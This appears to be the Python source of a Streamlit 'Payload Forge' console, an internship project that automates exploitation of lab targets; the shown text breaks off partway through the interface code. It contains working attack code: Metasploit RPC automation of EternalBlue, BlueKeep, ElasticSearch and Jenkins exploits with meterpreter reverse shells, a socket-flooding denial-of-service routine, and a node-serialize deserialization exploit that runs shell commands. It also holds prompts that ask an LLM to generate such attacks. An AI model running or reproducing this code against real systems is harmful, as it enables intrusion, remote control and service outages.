"""
PAYLOAD FORGE — AI-assisted exploitation console
------------------------------------------------
CVE description -> LLM-generated attack -> cross-verify -> exploit -> proof,
driven from one operator console. DEMO mode is safe (canned output);
LIVE mode wires the real LLM API + Metasploit RPC + Python payloads
against an isolated lab.

Supports 5 attacks across 2 engines:
  • Metasploit : EternalBlue (SMB), BlueKeep (RDP), ElasticSearch (web/Java)
  • Python     : connection-exhaustion DoS, Node.js deserialization RCE

Author: Shikha S  |  Internship project — Phase 2
Run:  streamlit run app.py
"""

import html as _html
import re
import time
import base64
import socket
import streamlit as st

st.set_page_config(page_title="Payload Forge", page_icon="⬢", layout="wide",
                   initial_sidebar_state="expanded")

# ---------------------------------------------------------------------------
# Identity / styling
# ---------------------------------------------------------------------------
st.markdown("""<style>
@import url('https://fonts.googleapis.com/css2?family=Space+Grotesk:wght@400;500;600;700&family=IBM+Plex+Mono:wght@400;500;600&display=swap');

:root{
  --bg:#0A0E14; --panel:#101621; --panel2:#141C28; --line:#202B3B;
  --ink:#D6E0EC; --muted:#6E7E92; --dim:#46566a;
  --amber:#F2A900; --amber-d:#b98500; --cyan:#35D6C4; --red:#FF5B52; --violet:#A99BFF;
}

/* strip streamlit chrome */
#MainMenu, header[data-testid="stHeader"], footer, [data-testid="stToolbar"],
[data-testid="stDecoration"]{ display:none !important; }

.stApp{
  background:
    linear-gradient(rgba(255,169,0,0.015) 1px, transparent 1px) 0 0 / 100% 34px,
    radial-gradient(1200px 500px at 80% -10%, rgba(53,214,196,0.05), transparent 60%),
    var(--bg);
  color:var(--ink);
  font-family:'Space Grotesk',sans-serif;
}
.block-container{ padding-top:1.2rem; max-width:1150px; }

h1,h2,h3,h4{ font-family:'Space Grotesk',sans-serif; color:var(--ink); letter-spacing:-0.01em; }

/* ---- HUD command bar ---- */
.hud{ display:flex; align-items:center; justify-content:space-between;
      border:1px solid var(--line); border-left:3px solid var(--amber);
      background:linear-gradient(90deg, rgba(242,169,0,0.06), transparent 40%), var(--panel);
      padding:14px 20px; border-radius:4px; margin-bottom:6px; }
.hud-brand{ font-weight:700; font-size:1.55rem; letter-spacing:0.02em; }
.hud-brand .hex{ color:var(--amber); }
.hud-sub{ font-family:'IBM Plex Mono',monospace; color:var(--muted);
          font-size:0.72rem; margin-top:2px; }
.hud-stats{ display:flex; gap:10px; font-family:'IBM Plex Mono',monospace; }
.stat{ text-align:right; padding:0 12px; border-left:1px solid var(--line); }
.stat .l{ color:var(--dim); font-size:0.6rem; letter-spacing:0.15em; }
.stat .v{ color:var(--ink); font-size:0.9rem; font-weight:500; }
.stat .v.amber{ color:var(--amber);} .stat .v.red{ color:var(--red);} .stat .v.cyan{ color:var(--cyan);}

/* ---- stage header (operation is a real sequence) ---- */
.stage{ display:flex; align-items:center; gap:14px; margin:26px 0 12px; }
.stage-no{ font-family:'IBM Plex Mono',monospace; font-weight:600; font-size:0.78rem;
           color:var(--bg); background:var(--amber); width:30px; height:30px;
           display:flex; align-items:center; justify-content:center;
           clip-path:polygon(15% 0,85% 0,100% 50%,85% 100%,15% 100%,0 50%); }
.stage-no.v{ background:var(--violet);} .stage-no.c{ background:var(--cyan);}
.stage-ttl{ font-weight:600; font-size:1.02rem; letter-spacing:0.01em; }
.stage-ttl small{ color:var(--muted); font-weight:400; font-family:'IBM Plex Mono',monospace;
                  font-size:0.72rem; margin-left:8px; }
.stage-rule{ flex:1; height:1px; background:linear-gradient(90deg,var(--line),transparent); }

/* ---- info panel ---- */
.panel{ background:var(--panel); border:1px solid var(--line); border-radius:4px;
        padding:14px 16px; font-family:'IBM Plex Mono',monospace; font-size:0.8rem; }
.panel .row{ display:flex; justify-content:space-between; padding:3px 0;
             border-bottom:1px dashed #1a2433; }
.panel .row:last-child{ border-bottom:0; }
.panel .k{ color:var(--muted); } .panel .vv{ color:var(--ink); }
.panel .desc{ color:var(--dim); margin-top:8px; font-size:0.76rem; line-height:1.5; }

/* ---- terminal window ---- */
.term{ border:1px solid var(--line); border-radius:5px; overflow:hidden; margin:6px 0 2px;
       box-shadow:0 10px 30px rgba(0,0,0,0.35); }
.term-bar{ background:#0C1420; border-bottom:1px solid var(--line); padding:7px 12px;
           display:flex; align-items:center; gap:7px; }
.dot{ width:10px; height:10px; border-radius:50%; display:inline-block; }
.d1{ background:#ff5f56;} .d2{ background:#f2a900;} .d3{ background:#35d6c4;}
.term-path{ margin-left:8px; font-family:'IBM Plex Mono',monospace; color:var(--dim);
            font-size:0.72rem; }
.term-body{ background:#070B11; color:#cfe0f0; font-family:'IBM Plex Mono',monospace;
            font-size:0.79rem; line-height:1.5; padding:13px 15px; margin:0;
            white-space:pre-wrap; }
.term-body .ok{ color:var(--cyan);} .term-body .warn{ color:var(--amber);} .term-body .cmd{ color:var(--violet);}
.term-body .bad{ color:var(--red);}

/* ---- LED status pills ---- */
.pill{ display:inline-flex; align-items:center; gap:7px; font-family:'IBM Plex Mono',monospace;
       font-size:0.72rem; font-weight:500; padding:4px 11px; border-radius:3px;
       border:1px solid var(--line); background:var(--panel2); }
.pill .led{ width:8px; height:8px; border-radius:50%; }
.pill.ok{ color:var(--cyan); border-color:rgba(53,214,196,0.3);} .pill.ok .led{ background:var(--cyan); box-shadow:0 0 8px var(--cyan);}
.pill.warn{ color:var(--amber); border-color:rgba(242,169,0,0.3);} .pill.warn .led{ background:var(--amber);}
.pill.red{ color:var(--red); border-color:rgba(255,91,82,0.3);} .pill.red .led{ background:var(--red); box-shadow:0 0 8px var(--red);}
.pill.vio{ color:var(--violet); border-color:rgba(169,155,255,0.3);} .pill.vio .led{ background:var(--violet);}

/* ---- buttons: amber execute controls ---- */
div.stButton > button{
  background:var(--amber); color:#1a1200; font-family:'IBM Plex Mono',monospace;
  font-weight:600; letter-spacing:0.06em; text-transform:uppercase; font-size:0.78rem;
  border:0; border-radius:3px; padding:10px 20px; transition:all .15s; }
div.stButton > button:hover{ background:#ffbe1a; box-shadow:0 0 18px rgba(242,169,0,0.35); color:#140e00; }
div.stButton > button:disabled{ background:#20160033; color:var(--dim); border:1px solid var(--line); }

/* ---- inputs / sidebar ---- */
section[data-testid="stSidebar"]{ background:var(--panel); border-right:1px solid var(--line); }
section[data-testid="stSidebar"] .block-container{ padding-top:1rem; }
[data-testid="stTextInput"] input{
  background:#0b1017 !important; color:var(--ink) !important; border:1px solid var(--line) !important;
  border-radius:3px !important; font-family:'IBM Plex Mono',monospace !important; font-size:0.82rem !important; }
[data-testid="stTextInput"] input:focus{ border-color:var(--amber) !important; box-shadow:0 0 0 1px var(--amber) !important; }
div[data-baseweb="select"] > div{ background:#0b1017 !important; border:1px solid var(--line) !important;
  font-family:'IBM Plex Mono',monospace !important; }
.stSelectbox label, [data-testid="stTextInput"] label, .stToggle label{
  color:var(--muted) !important; font-family:'IBM Plex Mono',monospace !important;
  font-size:0.72rem !important; letter-spacing:0.04em; }
.op-label{ font-family:'IBM Plex Mono',monospace; color:var(--amber); font-size:0.68rem;
           letter-spacing:0.22em; margin:10px 0 2px; }
hr{ border-color:var(--line); }
.stAlert{ border-radius:4px; font-family:'IBM Plex Mono',monospace; }

/* ---- cross-verify checklist ---- */
.cv{ font-family:'IBM Plex Mono',monospace; font-size:0.76rem; margin-top:8px; }
.cv .ln{ padding:2px 0; } .cv .pass{ color:var(--cyan);} .cv .fail{ color:var(--red);}
</style>
""", unsafe_allow_html=True)


# ---------------------------------------------------------------------------
# helper: fill {t}/{a}/{lport} placeholders WITHOUT str.format
# (payload references contain literal { } braces, so .format would break)
# ---------------------------------------------------------------------------
def _fill(s, t, a, lport):
    return (s.replace("{t}", str(t)).replace("{a}", str(a))
             .replace("{lport}", str(lport)))


# ---------------------------------------------------------------------------
# Vulnerability catalogue  (one entry per attack — add more here)
#   kind     : "metasploit" | "python"
#   status   : "ready" (live-proven) | "wired" (code ready, test pending)
#   scanner  : msf aux module for the verify step (metasploit only, optional)
#   module   : msf exploit/aux module to run
#   payload  : msf payload
#   rport    : service port
#   runner   : key into PY_RUNNERS (python only)
#   prompt   : the LLM prompt designed for THIS vuln
#   reference: known-good procedure (fallback + cross-verify baseline)
#   verify   : (label, token) pairs the LLM output must contain
# ---------------------------------------------------------------------------
VULNS = {
    "EternalBlue — SMBv1 RCE": {
        "cve": "CVE-2017-0144", "service": "SMBv1 / TCP 445", "kind": "metasploit",
        "status": "ready", "rport": "445",
        "scanner": "auxiliary/scanner/smb/smb_ms17_010", "scan_marker": "VULNERABLE",
        "module": "exploit/windows/smb/ms17_010_eternalblue",
        "payload": "windows/x64/meterpreter/reverse_tcp", "destructive": False,
        "desc": "SMBv1 server in Microsoft Windows lets remote attackers execute "
                "arbitrary code via crafted packets — classic Windows SMB RCE.",
        "prompt": ("You are a penetration-testing assistant for an AUTHORIZED, isolated lab. "
                   "Produce the exact Metasploit msfconsole commands to exploit {cve} ({desc}). "
                   "Target RHOSTS={t}, SMB port 445, x64 Windows. Attacker LHOST={a}, LPORT={lport}, "
                   "x64 meterpreter reverse_tcp. Return ONLY msfconsole commands, one per line."),
        "reference": ("use exploit/windows/smb/ms17_010_eternalblue\nset RHOSTS {t}\nset RPORT 445\n"
                      "set PAYLOAD windows/x64/meterpreter/reverse_tcp\nset LHOST {a}\n"
                      "set LPORT {lport}\ncheck\nrun"),
        "verify": [("exploit module", "ms17_010_eternalblue"), ("meterpreter payload", "meterpreter"),
                   ("target host", "{t}"), ("callback host", "{a}")],
    },

    "BlueKeep — RDP RCE": {
        "cve": "CVE-2019-0708", "service": "RDP / TCP 3389", "kind": "metasploit",
        "status": "wired", "rport": "3389",
        "scanner": "auxiliary/scanner/rdp/cve_2019_0708_bluekeep", "scan_marker": "VULNERABLE",
        "module": "exploit/windows/rdp/cve_2019_0708_bluekeep_rce",
        "payload": "windows/x64/meterpreter/reverse_tcp", "destructive": True,
        "desc": "Pre-auth remote code execution in Remote Desktop Services (RDP). "
                "Scanner detection is safe; the RCE module can BSOD the target.",
        "prompt": ("AUTHORIZED isolated lab. For {cve} ({desc}) on RHOSTS={t}, RDP port 3389: "
                   "first the Metasploit scanner module to safely CONFIRM the host is vulnerable, "
                   "then (noting BSOD risk) the RCE module with LHOST={a}, LPORT={lport}, "
                   "target index for a VirtualBox VM. Return ONLY msfconsole commands, one per line."),
        "reference": ("use auxiliary/scanner/rdp/cve_2019_0708_bluekeep\nset RHOSTS {t}\nrun\n"
                      "# if VULNERABLE and BSOD risk accepted:\n"
                      "use exploit/windows/rdp/cve_2019_0708_bluekeep_rce\nset RHOSTS {t}\n"
                      "set PAYLOAD windows/x64/meterpreter/reverse_tcp\nset LHOST {a}\n"
                      "set LPORT {lport}\nset target 2\nexploit"),
        "verify": [("rdp cve 0708", "0708"), ("target host", "{t}"), ("rdp/bluekeep", "bluekeep")],
    },

    "ElasticSearch — Dynamic Script RCE": {
        "cve": "CVE-2014-3120", "service": "ElasticSearch / TCP 9200", "kind": "metasploit",
        "status": "wired", "rport": "9200",
        "scanner": None, "scan_marker": "",
        "module": "exploit/multi/elasticsearch/script_mvel_rce",
        "payload": "java/meterpreter/reverse_tcp", "destructive": False,
        "desc": "ElasticSearch before 1.2 ships with dynamic scripting (MVEL) enabled by default, "
                "allowing remote code execution via a crafted search request. Matches this lab's ES 1.1.1.",
        "prompt": ("AUTHORIZED isolated lab. Produce the Metasploit msfconsole commands to exploit "
                   "{cve} ({desc}) on RHOSTS={t}, port 9200, using a java meterpreter reverse_tcp "
                   "payload back to LHOST={a}, LPORT={lport}. Return ONLY msfconsole commands, one per line."),
        "reference": ("use exploit/multi/elasticsearch/script_mvel_rce\nset RHOSTS {t}\n"
                      "set RPORT 9200\nset PAYLOAD java/meterpreter/reverse_tcp\nset LHOST {a}\n"
                      "set LPORT {lport}\nexploit"),
        "verify": [("es module", "script_mvel_rce"), ("port 9200", "9200"), ("target host", "{t}")],
    },

    "Connection-Exhaustion DoS (Python)": {
        "cve": "N/A (resource-exhaustion)", "service": "any TCP port", "kind": "python",
        "status": "wired", "runner": "dos", "py_port_key": "dos_port",
        "module": "payloads/dos_flood.py", "payload": "Python socket flood", "destructive": True,
        "desc": "Non-Metasploit Python payload: opens many concurrent sockets to exhaust the "
                "target service's connection capacity, measuring latency before / under / after load.",
        "prompt": ("AUTHORIZED isolated lab. Write a Python 3 script (standard library only) that "
                   "performs a connection-exhaustion denial-of-service against {t} on a chosen TCP "
                   "port: open many concurrent sockets, hold them, and measure the target's response "
                   "latency before, during and after. Return ONLY the Python code."),
        "reference": ("# Python connection-exhaustion DoS (no Metasploit)\n"
                      "python3 payloads/dos_flood.py --target {t} --port 3389 --seconds 8 --workers 150\n"
                      "# baseline probe -> flood N sockets -> probe under load -> release -> probe recovery"),
        "verify": [("python", "python"), ("socket flood", "socket"), ("target host", "{t}")],
    },

    "Node.js Deserialization RCE (Python)": {
        "cve": "CVE-2017-5941", "service": "HTTP / Node app port", "kind": "python",
        "status": "wired", "runner": "node", "py_port_key": "node_port",
        "module": "payloads/node_serialize_exploit.py", "payload": "Python RCE exploit", "destructive": False,
        "desc": "Non-Metasploit Python payload: insecure deserialization in node-serialize lets an "
                "attacker run OS commands via a crafted base64 cookie — demonstrated on a vulnerable Node app.",
        "prompt": ("AUTHORIZED isolated lab. Write a Python 3 exploit for {cve} (Node.js node-serialize "
                   "insecure deserialization) against http://{t}:3000 : build a base64 node-serialize "
                   "payload with an immediately-invoked function that runs a shell command via "
                   "child_process.exec and writes the output to a file the app serves, then fetch that "
                   "file to prove RCE. Return ONLY the Python code."),
        "reference": ("# Node.js insecure deserialization RCE - CVE-2017-5941 (no Metasploit)\n"
                      "python3 payloads/node_serialize_exploit.py --target {t} --port 3000 --cmd whoami\n"
                      '# malicious cookie: {"username":"_$$ND_FUNC$$_function(){'
                      "require('child_process').exec('whoami > rce_proof.txt')}()\"}\n"
                      "# then GET /rce_proof.txt to read the command output"),
        "verify": [("node-serialize", "serialize"), ("child_process", "child_process"),
                   ("target host", "{t}")],
    },

    "Jenkins — Script Console RCE": {
        "cve": "N/A (unauth script console)", "service": "Jenkins / TCP 8484", "kind": "metasploit",
        "status": "wired", "rport": "8484", "scanner": None, "scan_marker": "",
        "module": "exploit/multi/http/jenkins_script_console",
        "payload": "windows/meterpreter/reverse_tcp", "destructive": False,
        "desc": "Jenkins exposes a Groovy Script Console with no authentication, letting anyone run "
                "arbitrary code on the server — a misconfiguration RCE, not a memory bug.",
        "prompt": ("AUTHORIZED isolated lab. Produce the Metasploit msfconsole commands to exploit the "
                   "unauthenticated Jenkins Groovy script console on RHOSTS={t}, port 8484, Windows target, "
                   "with a windows meterpreter reverse_tcp payload to LHOST={a}, LPORT={lport}. "
                   "Return ONLY msfconsole commands, one per line."),
        "reference": ("use exploit/multi/http/jenkins_script_console\nset RHOSTS {t}\nset RPORT 8484\n"
                      "set TARGETURI /\nset target 0\nset PAYLOAD windows/meterpreter/reverse_tcp\n"
                      "set LHOST {a}\nset LPORT {lport}\nexploit"),
        "verify": [("jenkins module", "jenkins_script_console"), ("port 8484", "8484"),
                   ("target host", "{t}")],
    },
}


# ---------------------------------------------------------------------------
# Metasploit back-end (LIVE = real msfrpcd)
# ---------------------------------------------------------------------------
def _msf_client():
    from pymetasploit3.msfrpc import MsfRpcClient
    return MsfRpcClient(st.session_state.msf_pass,
                        server=st.session_state.rpc_host, port=55553, ssl=False)

def _console_run(client, cmds, max_wait=60):
    con = client.consoles.console()
    con.write("\n".join([c for c in cmds if c]) + "\n")
    data, stable = "", 0
    for _ in range(max_wait):
        time.sleep(1)
        r = con.read()
        data += r.get("data", "")
        if not r.get("busy", False):
            stable += 1
            if stable >= 3:
                break
        else:
            stable = 0
    try:
        con.destroy()
    except Exception:
        pass
    return data.strip()


# ---------------------------------------------------------------------------
# Python payload engine (LIVE = real sockets / HTTP, no Metasploit)
# ---------------------------------------------------------------------------
def _probe(host, port, timeout=2.0):
    """Return (reachable, latency_ms)."""
    t0 = time.time()
    try:
        s = socket.create_connection((host, int(port)), timeout=timeout)
        s.close()
        return True, round((time.time() - t0) * 1000, 1)
    except Exception:
        return False, None


def py_dos(t, vuln, a, lport):
    """Connection-exhaustion DoS: open many sockets, measure impact. Bounded + self-cleaning."""
    port = st.session_state.get("dos_port", "3389") or "3389"
    dur = int(st.session_state.get("dos_seconds", "8") or 8)
    workers = int(st.session_state.get("dos_workers", "150") or 150)
    up0, ms0 = _probe(t, port)
    L = [f"[*] Python connection-exhaustion DoS -> {t}:{port}",
         f"[*] baseline: " + (f"OPEN ({ms0} ms)" if up0 else "unreachable — service may be down")]
    if not up0:
        return "\n".join(L + [f"[-] target port closed; nothing to exhaust"]), False, {"opened": 0, "port": port}
    socks, opened, refused = [], 0, 0
    t_end = time.time() + dur
    while time.time() < t_end and len(socks) < workers:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect((t, int(port)))
            try:
                s.send(b"GET / HTTP/1.1\r\nHost: x\r\n")   # partial request, held open
            except Exception:
                pass
            socks.append(s)
            opened += 1
        except Exception:
            refused += 1
    up_load, ms_load = _probe(t, port, timeout=3)
    for s in socks:
        try:
            s.close()
        except Exception:
            pass
    time.sleep(1.5)
    up1, ms1 = _probe(t, port)
    degraded = (not up_load) or (ms_load and ms0 and ms_load > ms0 * 1.5)
    L += [f"[*] flooded {opened} concurrent sockets over {dur}s ({refused} refused)",
          (f"[+] under load: " + ("UNREACHABLE — service saturated" if not up_load
            else f"{ms_load} ms " + ("(DEGRADED, " + f"{round(ms_load/ms0,1)}x slower)" if degraded else "(nominal)"))),
          f"[*] post-attack recovery: " + (f"OPEN ({ms1} ms)" if up1 else "still recovering")]
    outcome = {"opened": opened, "port": port, "degraded": bool(degraded)}
    # success = the attack ran and we captured before/under/after measurements
    return "\n".join(L), opened > 0, outcome


def py_node_serialize(t, vuln, a, lport):
    """CVE-2017-5941 node-serialize RCE against a vulnerable Node app; proves RCE via output file."""
    import requests
    port = st.session_state.get("node_port", "3000") or "3000"
    cmd = st.session_state.get("node_cmd", "whoami") or "whoami"
    base = f"http://{t}:{port}"
    L = [f"[*] Node.js insecure-deserialization RCE -> {base}  (CVE-2017-5941)"]
    # IIFE node-serialize payload: runs the command, writes output to a file the app serves
    js = ("_$$ND_FUNC$$_function(){require('child_process').exec('"
          + cmd + " > rce_proof.txt',function(e,so,se){});}()")
    cookie = base64.b64encode(('{"username":"' + js + '"}').encode()).decode()
    try:
        r0 = requests.get(base + "/", timeout=5)
        L.append(f"[*] target reachable: HTTP {r0.status_code}")
    except Exception as e:
        return "\n".join(L + [f"[-] target not reachable: {e}"]), False, {"port": port, "cmd": cmd}
    try:
        requests.get(base + "/", headers={"Cookie": "profile=" + cookie}, timeout=8)
        L.append("[*] sent crafted base64 'profile' cookie -> unserialize() triggers the IIFE")
        time.sleep(1.8)
        proof = requests.get(base + "/rce_proof.txt", timeout=5)
        if proof.status_code == 200 and proof.text.strip():
            out = proof.text.strip()
            L += [f"[+] REMOTE CODE EXECUTION confirmed — output of '{cmd}':",
                  "    " + out.replace("\n", "\n    ")]
            return "\n".join(L), True, {"port": port, "cmd": cmd, "result": out}
        L.append(f"[-] no proof file returned (HTTP {proof.status_code}) — is the vulnerable app running?")
        return "\n".join(L), False, {"port": port, "cmd": cmd}
    except Exception as e:
        return "\n".join(L + [f"[-] exploit error: {e}"]), False, {"port": port, "cmd": cmd}


PY_RUNNERS = {"dos": py_dos, "node": py_node_serialize}


# ---------------------------------------------------------------------------
# LLM generation + cross-verification
# ---------------------------------------------------------------------------
def llm_generate(vuln, t, a, lport, live, api_url, api_key, model):
    ref = _fill(vuln["reference"], t, a, lport)
    if not live:
        time.sleep(1.1)
        return f"# AI-generated procedure — {vuln['cve']}\n{ref}"
    import requests
    desc = vuln["desc"]
    prompt = _fill(vuln["prompt"], t, a, lport).replace("{cve}", vuln["cve"]).replace("{desc}", desc)
    try:
        r = requests.post(api_url, timeout=90,
                          headers={"Authorization": f"Bearer {api_key}", "Content-Type": "application/json"},
                          json={"model": model,
                                "messages": [{"role": "user", "content": prompt}],
                                "max_tokens": 500, "temperature": 0.2})
        r.raise_for_status()
        return r.json()["choices"][0]["message"]["content"].strip()
    except Exception as e:
        return (f"# [LLM API unreachable: {e}]\n# Falling back to the known procedure:\n{ref}")


def cross_verify(generated, vuln, t, a, lport):
    """Check the LLM output actually references the correct module/technique/target
       (guards against a hallucinated or wrong payload before you run it)."""
    g = (generated or "").lower()
    checks = []
    for label, tok in vuln.get("verify", []):
        want = _fill(tok, t, a, lport)
        checks.append((label, want, want.lower() in g))
    passed = sum(1 for _, _, ok in checks if ok)
    return (passed == len(checks) and checks != []), checks, passed


# ---------------------------------------------------------------------------
# Scan / exploit / proof  (type-aware)
# ---------------------------------------------------------------------------
def run_scanner(vuln, t, live):
    if not live:
        time.sleep(0.9)
        if vuln["kind"] == "metasploit" and vuln.get("scanner"):
            return (f"[*] {t}:{vuln['rport']} - using {vuln['scanner']}\n"
                    f"[+] {t}:{vuln['rport']} - Host is likely VULNERABLE to {vuln['cve']}!\n"
                    f"[*] Scanned 1 of 1 hosts (100% complete)"), True
        return (f"[*] Probing {t}:{vuln.get('rport','?')} ({vuln['service']})\n"
                f"[+] {t} - service reachable - candidate for {vuln['cve']}\n"
                f"[*] 1 of 1 hosts (100% complete)"), True

    # LIVE
    if vuln["kind"] == "metasploit" and vuln.get("scanner"):
        c = _msf_client()
        cmds = [f"use {vuln['scanner']}", f"set RHOSTS {t}"]
        if vuln.get("rport"):
            cmds.append(f"set RPORT {vuln['rport']}")
        cmds.append("run")
        out = _console_run(c, cmds, max_wait=45)
        return out, (vuln.get("scan_marker", "VULNERABLE").upper() in out.upper())

    # no dedicated scanner (ElasticSearch, python attacks) -> TCP reachability probe
    port = (st.session_state.get(vuln["py_port_key"]) if vuln.get("py_port_key")
            else vuln.get("rport")) or vuln.get("rport") or "80"
    up, ms = _probe(t, port)
    if up:
        out = (f"[*] Probing {t}:{port} ({vuln['service']})\n"
               f"[+] {t}:{port} - OPEN ({ms} ms) - service reachable, candidate for {vuln['cve']}\n"
               f"[*] 1 of 1 hosts (100% complete)")
    else:
        out = (f"[*] Probing {t}:{port} ({vuln['service']})\n"
               f"[-] {t}:{port} - closed/filtered - service not reachable")
    return out, up


def run_exploit(vuln, t, a, lport, live):
    if not live:
        time.sleep(1.6)
        if vuln["kind"] == "python" and vuln.get("runner") == "node":
            return ("[*] Node.js RCE -> http://{t}:3000 (CVE-2017-5941)\n"
                    "[*] sent crafted base64 'profile' cookie -> unserialize triggers IIFE\n"
                    "[+] REMOTE CODE EXECUTION confirmed — output of 'whoami':\n"
                    "    nt authority\\system").replace("{t}", t), True, {"cmd": "whoami", "result": "nt authority\\system", "port": "3000"}
        if vuln["kind"] == "python" and vuln.get("runner") == "dos":
            return ("[*] Python connection-exhaustion DoS -> {t}:3389\n"
                    "[*] baseline: OPEN (1.2 ms)\n"
                    "[*] flooded 150 concurrent sockets over 8s (0 refused)\n"
                    "[+] under load: UNREACHABLE — service saturated\n"
                    "[*] post-attack recovery: OPEN (4.1 ms)").replace("{t}", t), True, {"opened": 150, "port": "3389", "degraded": True}
        # metasploit canned
        return (f"[*] Started reverse TCP handler on {a}:{lport}\n"
                f"[*] {t}:{vuln.get('rport','445')} - Connecting to target for exploitation.\n"
                f"[+] {t} - exploit sent, overwrite completed successfully!\n"
                f"[*] Sending stage to target.\n"
                f"[*] Meterpreter session 1 opened ({a}:{lport} -> {t})\n"
                f"[+] =-=-=-=-=-=-=-=-=-=-=-=-WIN-=-=-=-=-=-=-=-=-=-=-=-="), True, {}

    # LIVE
    if vuln["kind"] == "python":
        runner = PY_RUNNERS[vuln["runner"]]
        return runner(t, vuln, a, lport)

    # metasploit
    c = _msf_client()
    cmds = [f"use {vuln['module']}", f"set RHOSTS {t}"]
    if vuln.get("rport"):
        cmds.append(f"set RPORT {vuln['rport']}")
    if vuln.get("payload"):
        cmds.append(f"set PAYLOAD {vuln['payload']}")
    cmds += [f"set LHOST {a}", f"set LPORT {lport}", "exploit -z"]
    out = _console_run(c, cmds, max_wait=85)
    opened = ("meterpreter session" in out.lower()) or ("session 1 opened" in out.lower()) \
             or (len(c.sessions.list) > 0)
    return out, opened, {}


def session_proof(live):
    if not live:
        return ("meterpreter > getuid\nServer username: NT AUTHORITY\\SYSTEM\n\n"
                "meterpreter > sysinfo\nComputer     : METASPLOITABLE3\n"
                "OS           : Windows Server 2008 R2 (6.1 Build 7601, SP1)\n"
                "Architecture : x64\nMeterpreter  : x64/windows")
    c = _msf_client()
    sess = c.sessions.list
    if not sess:
        return "(no active session)"
    sid = list(sess.keys())[0]
    s = c.sessions.session(sid)
    s.write("getuid"); time.sleep(2); o = s.read()
    s.write("sysinfo"); time.sleep(2); o += "\n" + s.read()
    return o.strip()


# ---------------------------------------------------------------------------
# UI helpers
# ---------------------------------------------------------------------------
def term(body, path="root@kali:~#"):
    b = _html.escape(body)
    b = (b.replace("[+]", "<span class='ok'>[+]</span>")
          .replace("[*]", "<span class='warn'>[*]</span>")
          .replace("[-]", "<span class='bad'>[-]</span>")
          .replace("VULNERABLE", "<span class='ok'>VULNERABLE</span>")
          .replace("REMOTE CODE EXECUTION", "<span class='ok'>REMOTE CODE EXECUTION</span>")
          .replace("UNREACHABLE", "<span class='bad'>UNREACHABLE</span>")
          .replace("WIN", "<span class='ok'>WIN</span>")
          .replace("NT AUTHORITY\\SYSTEM", "<span class='ok'>NT AUTHORITY\\SYSTEM</span>"))
    b = b.replace("\n", "<br>")
    st.markdown(f"<div class='term'><div class='term-bar'><span class='dot d1'></span>"
                f"<span class='dot d2'></span><span class='dot d3'></span>"
                f"<span class='term-path'>{path}</span></div>"
                f"<div class='term-body'>{b}</div></div>", unsafe_allow_html=True)

def stage(no, title, sub="", variant=""):
    st.markdown(f"<div class='stage'><div class='stage-no {variant}'>{no}</div>"
                f"<div class='stage-ttl'>{title}<small>{sub}</small></div>"
                f"<div class='stage-rule'></div></div>", unsafe_allow_html=True)

def pill(text, kind="warn"):
    return f"<span class='pill {kind}'><span class='led'></span>{text}</span>"

def card(label, value, color="#35d6c4", size="1.3rem"):
    return (f"<div class='panel'><div class='k' style='color:#6e7e92;font-size:0.68rem'>{label}</div>"
            f"<div style='color:{color};font-family:IBM Plex Mono;font-size:{size}'>{value}</div></div>")


# ---------------------------------------------------------------------------
# State
# ---------------------------------------------------------------------------
for k, v in {"generated": None, "scanned": None, "exploited": None, "session": None,
             "scan_ok": False, "sess_ok": False, "cv": None, "outcome": {}}.items():
    st.session_state.setdefault(k, v)

# ---------------------------------------------------------------------------
# Sidebar — control panel
# ---------------------------------------------------------------------------
with st.sidebar:
    st.markdown("<div class='op-label'>OPERATOR CONSOLE</div>", unsafe_allow_html=True)
    live = st.toggle("Live engagement", value=False,
                     help="Off = safe simulation. On = real LLM + Metasploit + Python payloads vs your lab.")
    st.markdown("<div class='op-label'>ENGAGEMENT TARGET</div>", unsafe_allow_html=True)
    attacker_ip = st.text_input("Operator host (LHOST)", "192.168.56.102")
    target_ip   = st.text_input("Target host (RHOSTS)", "192.168.56.10")
    lport       = st.text_input("Callback port (LPORT)", "4444")

    st.markdown("<div class='op-label'>LLM PROVIDER</div>", unsafe_allow_html=True)
    api_url = st.text_input("Inference endpoint", "https://router.huggingface.co/v1/chat/completions")
    model   = st.text_input("Model", "DeepHat/DeepHat-V1-7B:featherless-ai")
    api_key = st.text_input("API key / HF token", type="password")

    st.markdown("<div class='op-label'>METASPLOIT RPC</div>", unsafe_allow_html=True)
    st.session_state.rpc_host = st.text_input("RPC host (Kali IP)", "192.168.56.102",
                                              help="Where msfrpcd runs. Same machine = 127.0.0.1")
    st.session_state.msf_pass = st.text_input("RPC password", type="password",
                                              help="Start with: msfrpcd -P <pass> -S -a 0.0.0.0")

    st.markdown("<div class='op-label'>PYTHON PAYLOAD PARAMS</div>", unsafe_allow_html=True)
    st.session_state.node_port    = st.text_input("Node app port", "3000")
    st.session_state.node_cmd     = st.text_input("Node RCE command", "whoami")
    st.session_state.dos_port     = st.text_input("DoS target port", "3389")
    st.session_state.dos_seconds  = st.text_input("DoS duration (s)", "8")
    st.session_state.dos_workers  = st.text_input("DoS max sockets", "150")

    st.markdown("<div style='color:#46566a;font-family:IBM Plex Mono;font-size:0.68rem;"
                "margin-top:14px;line-height:1.5'>Authorized testing only. Confine all "
                "traffic to an isolated host-only lab you own.</div>", unsafe_allow_html=True)

mode_v = "LIVE" if live else "SIMULATION"
mode_cls = "red" if live else "cyan"

# ---------------------------------------------------------------------------
# HUD command bar
# ---------------------------------------------------------------------------
st.markdown(f"""
<div class='hud'>
  <div>
    <div class='hud-brand'>PAYLOAD <span class='hex'>⬢</span> FORGE</div>
    <div class='hud-sub'>ai-assisted exploitation console · cve → payload → breach · operator: shikha_s</div>
  </div>
  <div class='hud-stats'>
    <div class='stat'><div class='l'>MODE</div><div class='v {mode_cls}'>{mode_v}</div></div>
    <div class='stat'><div class='l'>LHOST</div><div class='v'>{attacker_ip}</div></div>
    <div class='stat'><div class='l'>RHOST</div><div class='v red'>{target_ip}</div></div>
  </div>
</div>
""", unsafe_allow_html=True)

# ---------------------------------------------------------------------------
# 01 — select vector
# ---------------------------------------------------------------------------
stage("01", "Select attack vector", "target vulnerability")
c1, c2 = st.columns([2, 3])
with c1:
    choice = st.selectbox("Vulnerability", list(VULNS.keys()), label_visibility="collapsed")
    vuln = VULNS[choice]
    engine = "Metasploit RPC" if vuln["kind"] == "metasploit" else "Python payload"
with c2:
    if vuln["status"] == "ready":
        stat = pill("ARMED · LIVE-PROVEN", "ok")
    elif vuln["status"] == "wired":
        stat = pill("WIRED · TEST PENDING", "vio")
    else:
        stat = pill("NOT WIRED", "warn")
